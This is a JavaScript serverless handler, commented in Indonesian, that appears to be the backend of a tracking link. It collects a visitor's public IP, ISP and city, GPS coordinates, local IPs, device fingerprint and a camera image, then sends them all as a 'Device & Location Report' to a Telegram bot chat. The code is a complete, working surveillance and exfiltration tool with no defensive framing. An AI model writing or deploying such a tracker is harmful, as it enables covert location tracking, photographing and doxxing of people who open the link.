import axios from 'axios';
import FormData from 'form-data';

// Sanitasi karakter HTML agar aman untuk Telegram parse_mode: 'HTML'
function escapeHtml(value) {
    if (value === null || value === undefined || value === '') return '-';
    return String(value)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

// Deteksi IP privat / lokal yang tidak perlu di-query ke ip-api.com
function isPrivateOrLocalIp(ip) {
    if (!ip) return true;
    return (
        ip === '127.0.0.1' ||
        ip === '::1' ||
        ip === 'localhost' ||
        ip.startsWith('10.') ||
        ip.startsWith('192.168.') ||
        /^172\.(1[6-9]|2[0-9]|3[0-1])\./.test(ip)
    );
}

// Klasifikasi Perangkat, OS, dan Browser secara akurat
function parseUserAgent(ua) {
    let deviceModel = 'Perangkat Tidak Diketahui';
    if (/ipad/i.test(ua)) deviceModel = 'Apple iPad';
    else if (/iphone/i.test(ua)) deviceModel = 'Apple iPhone';
    else if (/sm-|samsung/i.test(ua)) deviceModel = 'Samsung Galaxy';
    else if (/xiaomi|redmi|poco|miui|\bmi\s+[a-z0-9]/i.test(ua)) deviceModel = 'Xiaomi / Redmi / Poco';
    else if (/oppo|cph[0-9]{4}/i.test(ua)) deviceModel = 'Oppo';
    else if (/vivo|v[0-9]{4}/i.test(ua)) deviceModel = 'Vivo';
    else if (/realme|rmx[0-9]{4}/i.test(ua)) deviceModel = 'Realme';
    else if (/huawei|honor/i.test(ua)) deviceModel = 'Huawei / Honor';
    else if (/asus|rog/i.test(ua)) deviceModel = 'ASUS';
    else if (/infinix/i.test(ua)) deviceModel = 'Infinix';
    else if (/windows/i.test(ua)) deviceModel = 'Windows PC / Laptop';
    else if (/macintosh/i.test(ua)) deviceModel = 'MacBook / Mac';

    let os = 'Unknown OS';
    if (/android/i.test(ua)) os = 'Android';
    else if (/iphone|ipad|ipod/i.test(ua)) os = 'iOS / iPadOS';
    else if (/windows/i.test(ua)) os = 'Windows';
    else if (/macintosh|mac os x/i.test(ua)) os = 'macOS';
    else if (/linux/i.test(ua)) os = 'Linux';

    let browser = 'Unknown Browser';
    if (/instagram/i.test(ua)) browser = 'Instagram In-App Browser';
    else if (/whatsapp/i.test(ua)) browser = 'WhatsApp In-App Browser';
    else if (/fban|fbav|fbios/i.test(ua)) browser = 'Facebook In-App Browser';
    else if (/telegram/i.test(ua)) browser = 'Telegram In-App Browser';
    else if (/line\//i.test(ua)) browser = 'Line In-App Browser';
    else if (/tiktok|bytedancewebview/i.test(ua)) browser = 'TikTok In-App Browser';
    else if (/edg\/|edga\/|edgios\//i.test(ua)) browser = 'Microsoft Edge';
    else if (/crios\//i.test(ua)) browser = 'Google Chrome (iOS)';
    else if (/fxios\//i.test(ua)) browser = 'Mozilla Firefox (iOS)';
    else if (/samsungbrowser/i.test(ua)) browser = 'Samsung Internet';
    else if (/chrome\//i.test(ua) && !/opr\//i.test(ua)) browser = 'Google Chrome';
    else if (/safari\//i.test(ua) && !/chrome|crios/i.test(ua)) browser = 'Apple Safari';
    else if (/firefox\//i.test(ua)) browser = 'Mozilla Firefox';

    return { deviceModel, os, browser };
}

export default async function handler(req, res) {
    if (req.method !== 'POST') {
        res.setHeader('Allow', 'POST');
        return res.status(405).json({ status: 'error', message: 'Method not allowed' });
    }

    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!token || !chatId) {
        console.error('[track] Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID environment variables.');
        return res.status(500).json({ status: 'error', message: 'Server configuration error' });
    }

    // Parsing body secara defensif
    let body = req.body;
    if (typeof body === 'string') {
        try {
            body = JSON.parse(body);
        } catch {
            return res.status(400).json({ status: 'error', message: 'Invalid JSON payload' });
        }
    }
    body = body || {};

    // Ekstraksi & normalisasi IP Publik
    const rawIp = req.headers['x-forwarded-for'] || req.headers['x-real-ip'] || req.socket?.remoteAddress || '';
    const ipAddress = rawIp.split(',')[0].trim().replace(/^::ffff:/, '');
    const userAgent = req.headers['user-agent'] || '';

    const { latitude, longitude, accuracy, image, localIPs, deviceData } = body;

    // 1. Lookup ISP & Lokasi IP dengan batas waktu 3.5 detik
    let ispInfo = 'Tidak diketahui';
    if (!isPrivateOrLocalIp(ipAddress)) {
        try {
            const ipRes = await axios.get(
                `http://ip-api.com/json/${encodeURIComponent(ipAddress)}?fields=status,isp,org,city,regionName`,
                { timeout: 3500 }
            );
            if (ipRes.data && ipRes.data.status === 'success') {
                const provider = ipRes.data.isp || ipRes.data.org || 'Unknown';
                const locationParts = [ipRes.data.city, ipRes.data.regionName].filter(Boolean).join(', ');
                ispInfo = locationParts ? `${provider} (${locationParts})` : provider;
            }
        } catch {
            ispInfo = 'Gagal memuat info ISP';
        }
    } else if (ipAddress) {
        ispInfo = 'Jaringan Lokal / Loopback';
    }

    // 2. Ekstraksi Informasi Perangkat & Sensor
    const { deviceModel, os, browser } = parseUserAgent(userAgent);
    const d = (deviceData && typeof deviceData === 'object') ? deviceData : {};

    const ipListStr = Array.isArray(localIPs) && localIPs.length > 0
        ? localIPs.join(', ')
        : 'Tidak terdeteksi (mDNS / Diblokir)';

    const hasValidCoords = (
        typeof latitude === 'number' && Number.isFinite(latitude) &&
        typeof longitude === 'number' && Number.isFinite(longitude)
    );

    const mapsLine = hasValidCoords
        ? `<a href="https://www.google.com/maps?q=${latitude},${longitude}">Buka di Google Maps</a>`
        : `Tidak tersedia (Status: ${escapeHtml(d.gpsStatus || 'unknown')})`;

    const accuracyText = (typeof accuracy === 'number' && Number.isFinite(accuracy))
        ? `±${Math.round(accuracy)} meter`
        : '-';

    const captionText =
        `🚨 <b>Laporan Perangkat &amp; Lokasi</b>\n\n` +
        `📱 <b>Perangkat:</b> ${escapeHtml(deviceModel)}\n` +
        `💻 <b>OS / Browser:</b> ${escapeHtml(os)} | ${escapeHtml(browser)}\n` +
        `⚡ <b>CPU / RAM:</b> ${escapeHtml(d.hardwareConcurrency)} Core | ${escapeHtml(d.deviceMemory)}\n` +
        `📐 <b>Layar / Bahasa:</b> ${escapeHtml(d.screenResolution)} | ${escapeHtml(d.language)}\n` +
        `🕒 <b>Zona Waktu:</b> ${escapeHtml(d.timezone)}\n\n` +
        `🌐 <b>Public IP:</b> <code>${escapeHtml(ipAddress)}</code>\n` +
        `🏢 <b>ISP:</b> ${escapeHtml(ispInfo)}\n` +
        `🔌 <b>Local IP:</b> <code>${escapeHtml(ipListStr)}</code>\n\n` +
        `📍 <b>Koordinat:</b> ${hasValidCoords ? `<code>${latitude}, ${longitude}</code>` : 'N/A'}\n` +
        `🎯 <b>Akurasi GPS:</b> ${escapeHtml(accuracyText)}\n` +
        `📷 <b>Status Kamera:</b> ${escapeHtml(d.cameraStatus || (image ? 'captured' : 'none'))}\n` +
        `🗺️ <b>Peta:</b> ${mapsLine}`;

    const telegramBaseUrl = `https://api.telegram.org/bot${token}`;

    try {
        let photoSent = false;

        if (typeof image === 'string' && image.startsWith('data:image/')) {
            const base64Data = image.replace(/^data:image\/[a-zA-Z0-9+.-]+;base64,/, '');
            const buffer = Buffer.from(base64Data, 'base64');

            if (buffer.length > 0) {
                // Batas maksimal caption sendPhoto Telegram adalah 1024 karakter
                const safeCaption = captionText.length > 1024
                    ? `${captionText.slice(0, 1020)}...`
                    : captionText;

                const form = new FormData();
                form.append('chat_id', chatId);
                form.append('photo', buffer, { filename: 'capture.jpg', contentType: 'image/jpeg' });
                form.append('caption', safeCaption);
                form.append('parse_mode', 'HTML');

                try {
                    await axios.post(`${telegramBaseUrl}/sendPhoto`, form, {
                        headers: form.getHeaders(),
                        timeout: 10000
                    });
                    photoSent = true;
                } catch (photoErr) {
                    console.warn('[track] sendPhoto gagal, beralih ke sendMessage:', photoErr.response?.data || photoErr.message);
                }
            }
        }

        // Fallback ke sendMessage jika tidak ada foto atau sendPhoto gagal
        if (!photoSent) {
            await axios.post(
                `${telegramBaseUrl}/sendMessage`,
                {
                    chat_id: chatId,
                    text: captionText,
                    parse_mode: 'HTML',
                    disable_web_page_preview: false
                },
                { timeout: 10000 }
            );
        }

        return res.status(200).json({ status: 'success' });
    } catch (error) {
        const detail = error.response?.data || error.message;
        console.error('[track] Telegram API error:', detail);
        return res.status(502).json({ status: 'error', message: 'Failed to deliver notification' });
    }
}
